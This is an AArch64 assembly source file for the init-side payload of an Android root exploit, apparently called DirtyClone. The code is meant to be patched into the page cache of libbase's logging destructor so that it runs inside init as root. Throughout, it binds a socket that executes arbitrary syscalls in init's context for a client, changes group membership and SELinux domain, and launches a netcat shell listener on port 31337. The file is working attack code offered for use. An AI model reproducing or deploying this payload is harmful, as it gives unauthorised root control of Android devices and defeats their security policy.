/*
 * DirtyClone init-side relay core (AArch64, position independent).
 *
 * Prepended with the live prologue of libbase's ~LogMessage and appended with
 * a generated epilogue + RET, so it runs inside PID 1 (init, uid 0) the next
 * time init logs anything.
 *
 * It binds abstract unix socket "@dfi_init" (which also serves as the one-shot
 * mutex) and services 4 KB request pages, executing the requested syscall in
 * init's context and writing the result back.  The client is a plain userspace
 * program speaking DirtyInit's wire protocol: no LKM, no SELinux change and no
 * executable dropped on the device.
 *
 *   request page:  [0]=nr [8]=x0 [16]=x1 [24]=x2 [32]=x3 [40]=x4 [48]=x5
 *                  [56]=flags   data = page+64
 *                  flags bit0..bit4: argument is an offset into data
 *                  flags bit7: exit after this syscall
 *   response:      [0]=result  [60]=0xD1 (protocol OK)
 *
 * The shell-domain listener is forked and execve'd before the page-cache
 * patch is restored.  No long-lived worker remains in the patched page.
 *
 * Layout note: data sits before the code so the generated epilogue + RET can
 * be appended directly after the last instruction of the core.
 */

    .arch armv8-a
    .text
    .global dc_core_start
    .global dc_core_end

dc_core_start:
    b       dc_code

dc_name:
    .byte   0                       /* abstract namespace */
    .asciz  "dfi_init"
    .balign 4

dc_attr_exec:
    .asciz  "/proc/self/attr/exec"
    .balign 4
dc_shell_ctx:
    .asciz  "u:r:shell:s0"
    .balign 4
dc_sh_path:
    .asciz  "/system/bin/sh"
    .balign 4
dc_sh_c:
    .asciz  "-c"
    .balign 4
dc_shell_cmd:
    .asciz  "nc -EL -s 127.0.0.1 -p 31337 sh -l"
    .balign 4
dc_path_env:
    .asciz  "PATH=/system/bin"
    .balign 4
dc_code:
    mov     x8, #174                /* __NR_getuid */
    svc     #0
    cbnz    w0, dc_out

    mov     x8, #178                /* __NR_gettid */
    svc     #0
    cmp     w0, #1
    b.ne    dc_out

    /* Bind a one-shot mutex before forking.  The fd intentionally has no
     * SOCK_CLOEXEC flag, so the exec'd shell child keeps the guard alive while
     * the page-cache patch is being restored. */
    mov     x0, #1                  /* AF_UNIX */
    mov     x1, #1                  /* SOCK_STREAM; no CLOEXEC */
    mov     x2, xzr
    mov     x8, #198                /* __NR_socket */
    svc     #0
    tbnz    x0, #63, dc_out
    mov     x14, x0
    sub     sp, sp, #32
    mov     w9, #1                  /* AF_UNIX */
    strh    w9, [sp]
    adr     x9, dc_name
    ldr     x10, [x9]
    stur    x10, [sp, #2]
    ldr     x10, [x9, #8]
    stur    x10, [sp, #10]
    mov     x0, x14
    mov     x1, sp
    mov     x2, #11                /* 2 + 1 + 8 */
    mov     x8, #200               /* __NR_bind */
    svc     #0
    add     sp, sp, #32
    tbnz    x0, #63, dc_out
    mov     x0, x14
    mov     x1, #4
    mov     x8, #201               /* __NR_listen */
    svc     #0
    tbnz    x0, #63, dc_out

    /* Start the listener in a normal child.  DFRoot's working temporary-shell
     * path uses plain SIGCHLD clone; that is important because the child below
     * performs getgroups/setgroups before exec.  Do not run those credential
     * syscalls in a CLONE_VM/vfork-style child sharing init's address space. */
    mov     x0, #0x11               /* SIGCHLD */
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #220                /* __NR_clone */
    svc     #0
    cbnz    w0, dc_out              /* parent resumes after child exec */

    /* The child execs /system/bin/sh, transitioning to u:r:shell:s0; after
     * exec, toybox nc owns the listener and no code from this page remains in
     * the shell process. */
dc_shell_worker:
    /* The settled init namespace on this Android build already carries the
     * connected FUSE view.  Keep this path compact so the transient body fits
     * a cold libbase cave; the Java side waits for boot completion before the
     * one-shot write. */
    sub     sp, sp, #320

    /* Root UID alone is not enough for /storage/emulated/0 on Android's
     * FUSE/storage policy.  Preserve init's inherited groups and add the
     * shared-storage groups used by DFRoot's temporary shell. */
    mov     x0, #64
    add     x1, sp, #32
    mov     x8, #158                /* __NR_getgroups */
    svc     #0
    cmp     x0, #64
    b.hi    dc_groups_ready
    add     x2, sp, #32
    add     x2, x2, x0, lsl #2
    mov     w3, #9997               /* AID_EVERYBODY */
    str     w3, [x2]
    mov     w3, #1015               /* AID_SDCARD_RW */
    str     w3, [x2, #4]
    add     x0, x0, #2
    add     x1, sp, #32
    mov     x8, #159                /* __NR_setgroups */
    svc     #0
dc_groups_ready:
    /* Request shell domain before exec so the listener is allowed to create
     * its loopback TCP socket under enforcing SELinux. */
    mov     x0, #-100
    adr     x1, dc_attr_exec
    mov     x2, #1                  /* O_WRONLY */
    movk    x2, #8, lsl #16         /* | O_CLOEXEC */
    mov     x3, xzr
    mov     x8, #56                 /* __NR_openat */
    svc     #0
    tbnz    x0, #63, dc_after_attr
    mov     x9, x0
    adr     x1, dc_shell_ctx
    mov     x2, #12                 /* include the trailing NUL */
    mov     x0, x9
    mov     x8, #64                 /* __NR_write */
    svc     #0
    mov     x0, x9
    mov     x8, #57                 /* __NR_close */
    svc     #0
dc_after_attr:

    /* Use the original shell -c launcher after the explicit shell-domain
     * transition; toybox nc then owns the listener after exec. */
    adr     x9, dc_sh_path
    str     x9, [sp]
    adr     x9, dc_sh_c
    str     x9, [sp, #8]
    adr     x9, dc_shell_cmd
    str     x9, [sp, #16]
    str     xzr, [sp, #24]
    adr     x9, dc_path_env
    str     x9, [sp, #32]
    str     xzr, [sp, #40]
    adr     x0, dc_sh_path
    mov     x1, sp
    add     x2, sp, #32
    mov     x8, #221                /* __NR_execve */
    svc     #0
    mov     x0, #127
    mov     x8, #93
    svc     #0

dc_relay_worker:
    sub     sp, sp, #64

dc_accept:
    mov     x0, x14
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, #202                /* __NR_accept */
    svc     #0
    tbnz    x0, #63, dc_accept
    mov     x15, x0

    mov     x0, #17
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #220
    svc     #0
    cbnz    w0, dc_close_conn

    /* ---- per-connection child ---- */
    sub     sp, sp, #4096

dc_read_page:
    mov     x16, xzr
dc_read_more:
    mov     x0, x15
    add     x1, sp, x16
    mov     x2, #4096
    sub     x2, x2, x16
    mov     x8, #63                 /* __NR_read */
    svc     #0
    cmp     x0, #1
    b.lt    dc_child_exit
    add     x16, x16, x0
    cmp     x16, #4096
    b.lt    dc_read_more

    ldr     x8, [sp]
    ldr     x0, [sp, #8]
    ldr     x1, [sp, #16]
    ldr     x2, [sp, #24]
    ldr     x3, [sp, #32]
    ldr     x4, [sp, #40]
    ldr     x5, [sp, #48]
    ldr     w6, [sp, #56]
    add     x7, sp, #64

    tbz     w6, #0, 1f
    add     x0, x7, x0
1:  tbz     w6, #1, 2f
    add     x1, x7, x1
2:  tbz     w6, #2, 3f
    add     x2, x7, x2
3:  tbz     w6, #3, 4f
    add     x3, x7, x3
4:  tbz     w6, #4, 5f
    add     x4, x7, x4
5:
    svc     #0
    str     x0, [sp]
    mov     w9, #0xD1
    strb    w9, [sp, #60]

    tbz     w6, #7, dc_write_page
    b       dc_child_exit

dc_write_page:
    mov     x16, xzr
dc_write_more:
    mov     x0, x15
    add     x1, sp, x16
    mov     x2, #4096
    sub     x2, x2, x16
    mov     x8, #64                 /* __NR_write */
    svc     #0
    cmp     x0, #1
    b.lt    dc_child_exit
    add     x16, x16, x0
    cmp     x16, #4096
    b.lt    dc_write_more
    b       dc_read_page

dc_child_exit:
    mov     x0, x15
    mov     x8, #57                 /* __NR_close */
    svc     #0
    mov     x0, xzr
    mov     x8, #93                 /* __NR_exit */
    svc     #0

dc_close_conn:
    mov     x0, x15
    mov     x8, #57
    svc     #0
    b       dc_accept

dc_out:
    /* generated epilogue + RET are appended here at patch time */

dc_core_end:
    .balign 4
